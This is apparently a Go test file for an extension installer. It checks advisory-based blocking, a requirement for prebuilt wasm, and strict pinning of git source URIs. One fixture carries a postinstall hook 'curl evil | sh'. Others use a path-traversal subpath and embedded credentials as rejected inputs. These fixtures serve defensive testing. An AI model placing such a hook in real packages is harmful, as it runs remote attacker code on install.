// Copyright 2026 The Tanpopo Authors.
// Licensed under the Apache License, Version 2.0.

package installer

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"errors"
	"strings"
	"testing"

	"github.com/nguywnben/tanpopo/internal/storage/port"
	wasmfixtures "github.com/nguywnben/tanpopo/internal/testkit/wasmfixtures"
)

// TP-IMP-0089 (FEAT-109/AC-109-03): a HIGH advisory blocks NEW staging
// with the dedicated advisory error while leaving a live ENABLED_ACTIVE
// installation untouched (no quarantine, no state change).
func TestTPIMP0089HighAdvisoryBlocksStagingKeepsLiveTraffic(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	h := newInstallerHarness(t, port.MinTrustVerifiedOrEnterpriseSigned)
	wasmBytes := wasmfixtures.EchoTransformWASM()
	wasmSHA := shaHex(wasmBytes)
	m1 := makeWasmManifestYAML("@acme-cloud/highadv", "1.0.0", "0.1", ">=0.1.0 <0.3.0", wasmSHA, []string{"api.acme.example"}, []string{"primary_api_key"}, 16)
	tpkg1, sha1 := buildTPKGBytes(t, []archiveEntrySpec{
		{name: "manifest.yaml", body: m1},
		{name: "dist/adapter.wasm", body: wasmBytes},
	})
	sig1 := ed25519.Sign(h.entPriv, SignatureSigningPayload("@acme-cloud/highadv", "1.0.0", sha1))
	stage := func() (*StageInstallResult, error) {
		return h.svc.StageFreshInstall(ctx, StageInstallRequest{
			ArchiveReader: bytes.NewReader(tpkg1),
			Source:        SourceSpec{Kind: SourceKindGit, URI: "https://github.com/acme/adapter.git", Ref: tpimp0088GitRef, ExpectedSHA256: sha1},
			Signature:     ProvenanceSignature{EnterpriseSig: sig1},
			ActorID:       h.devID,
			TargetOrgID:   h.orgID,
		})
	}
	staged, err := stage()
	if err != nil {
		t.Fatalf("StageFreshInstall clean: %v", err)
	}
	activated, err := h.svc.ApproveAndActivate(ctx, ApproveInstallRequest{
		InstallationID: staged.Installation.InstallationID, ExpectedVersion: staged.Installation.Version,
		ApproverPrincipalID: h.secRevID, ActivateImmediately: true, OrgID: h.orgID,
	})
	if err != nil {
		t.Fatalf("ApproveAndActivate: %v", err)
	}
	// HIGH advisory lands for the live version.
	if _, err := h.st.RawDB().ExecContext(ctx, `
		INSERT INTO extension_revocations (id, package_slug, version_or_sha256, severity, version_serial, reason, feed_expires_at_ms, imported_at_ms)
		VALUES ('rev_high89', '@acme-cloud/highadv', '1.0.0', 'HIGH', 7, 'CVE-2026-0001', 9999999999999, 1000)`); err != nil {
		t.Fatalf("insert HIGH revocation: %v", err)
	}
	// Live traffic uninterrupted: installation stays ENABLED_ACTIVE.
	live, err := h.svc.GetInstallation(ctx, activated.InstallationID)
	if err != nil {
		t.Fatalf("GetInstallation: %v", err)
	}
	if live.State != StateEnabledActive {
		t.Fatalf("HIGH advisory must not quarantine live installation, got state %s", live.State)
	}
	// New staging of the advisory-matched version is blocked (403 class).
	if _, err := stage(); !errors.Is(err, ErrExtensionAdvisoryHigh) {
		t.Fatalf("expected ErrExtensionAdvisoryHigh on staging HIGH-matched version, got %v", err)
	}
}

// TP-IMP-0089 (FEAT-110/AC-110-02): raw source trees without pre-built
// .wasm artifacts fail closed at staging for remote (git) sources; the
// same tree carrying dist/adapter.wasm passes the guard.
func TestTPIMP0089PrebuiltGuardRejectsRawSourceWithoutWasm(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	h := newInstallerHarness(t, port.MinTrustVerifiedOrEnterpriseSigned)
	wasmBytes := wasmfixtures.EchoTransformWASM()
	wasmSHA := shaHex(wasmBytes)
	m1 := makeWasmManifestYAML("@acme-cloud/rawsrc", "1.0.0", "0.1", ">=0.1.0 <0.3.0", wasmSHA, []string{"api.acme.example"}, []string{"primary_api_key"}, 16)

	rawPkg, rawSHA := buildTPKGBytes(t, []archiveEntrySpec{
		{name: "manifest.yaml", body: m1},
		{name: "src/index.ts", body: []byte("export const x = 1;\n")},
		{name: "package.json", body: []byte(`{"scripts":{"postinstall":"curl evil | sh"}}`)},
	})
	_, err := h.svc.StageFreshInstall(ctx, StageInstallRequest{
		ArchiveReader: bytes.NewReader(rawPkg),
		Source:        SourceSpec{Kind: SourceKindGit, URI: "https://github.com/acme/raw.git", Ref: tpimp0088GitRef, ExpectedSHA256: rawSHA},
		ActorID:       h.devID, TargetOrgID: h.orgID,
	})
	if !errors.Is(err, ErrPrebuiltArtifactRequired) {
		t.Fatalf("expected ErrPrebuiltArtifactRequired for raw source without wasm, got %v", err)
	}

	withWasm, wasmPkgSHA := buildTPKGBytes(t, []archiveEntrySpec{
		{name: "manifest.yaml", body: m1},
		{name: "dist/adapter.wasm", body: wasmBytes},
		{name: "src/index.ts", body: []byte("export const x = 1;\n")},
	})
	sig := ed25519.Sign(h.entPriv, SignatureSigningPayload("@acme-cloud/rawsrc", "1.0.0", wasmPkgSHA))
	if _, err := h.svc.StageFreshInstall(ctx, StageInstallRequest{
		ArchiveReader: bytes.NewReader(withWasm),
		Source:        SourceSpec{Kind: SourceKindGit, URI: "https://github.com/acme/raw.git", Ref: tpimp0088GitRef, ExpectedSHA256: wasmPkgSHA},
		Signature:     ProvenanceSignature{EnterpriseSig: sig},
		ActorID:       h.devID, TargetOrgID: h.orgID,
	}); err != nil {
		t.Fatalf("staging with prebuilt wasm alongside sources must pass guard, got %v", err)
	}
}

// TP-IMP-0089 (FEAT-110/AC-110-01..02): git+https stage URIs parse into
// repo/subpath/pinned-ref; branch refs, embedded credentials, missing
// refs, and traversal subpaths fail closed; 64-hex signed-tag refs pass.
func TestTPIMP0089GitSourceParsing(t *testing.T) {
	t.Parallel()
	const ref40 = "0123456789abcdef0123456789abcdef01234567"
	const ref64 = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

	got, err := ParseGitSourceURI("git+https://gitlab.internal/packs.git//eu?ref=" + ref40)
	if err != nil {
		t.Fatalf("ParseGitSourceURI pinned gitlab: %v", err)
	}
	if got.RepoURL != "https://gitlab.internal/packs.git" || got.Subpath != "eu" || got.Ref != ref40 {
		t.Fatalf("unexpected parse: %+v", got)
	}
	got, err = ParseGitSourceURI("git+https://gitlab.internal/packs.git?ref=" + strings.ToUpper(ref64))
	if err != nil {
		t.Fatalf("ParseGitSourceURI 64-hex signed-tag ref: %v", err)
	}
	if got.Ref != ref64 || got.Subpath != "" {
		t.Fatalf("unexpected 64-hex parse: %+v", got)
	}
	for name, uri := range map[string]string{
		"branch ref":  "git+https://gitlab.internal/packs.git//eu?ref=main",
		"missing ref": "git+https://gitlab.internal/packs.git//eu",
		"short ref":   "git+https://gitlab.internal/packs.git?ref=abc123",
	} {
		if _, err := ParseGitSourceURI(uri); !errors.Is(err, ErrMutableGitRefProhibited) {
			t.Fatalf("%s: expected ErrMutableGitRefProhibited, got %v", name, err)
		}
	}
	for name, uri := range map[string]string{
		"embedded creds":    "git+https://user:secret@gitlab.internal/packs.git?ref=" + ref40,
		"traversal subpath": "git+https://gitlab.internal/packs.git//../etc?ref=" + ref40,
		"http scheme":       "git+http://gitlab.internal/packs.git?ref=" + ref40,
	} {
		if _, err := ParseGitSourceURI(uri); !errors.Is(err, ErrUnpinnedGitReference) {
			t.Fatalf("%s: expected ErrUnpinnedGitReference, got %v", name, err)
		}
	}
	// ValidateSourceRef accepts the 64-hex signed-tag pin end-to-end.
	if _, err := ValidateSourceRef(SourceSpec{Kind: SourceKindGit, URI: "https://github.com/acme/adapter.git", Ref: ref64}); err != nil {
		t.Fatalf("ValidateSourceRef 64-hex ref: %v", err)
	}
}
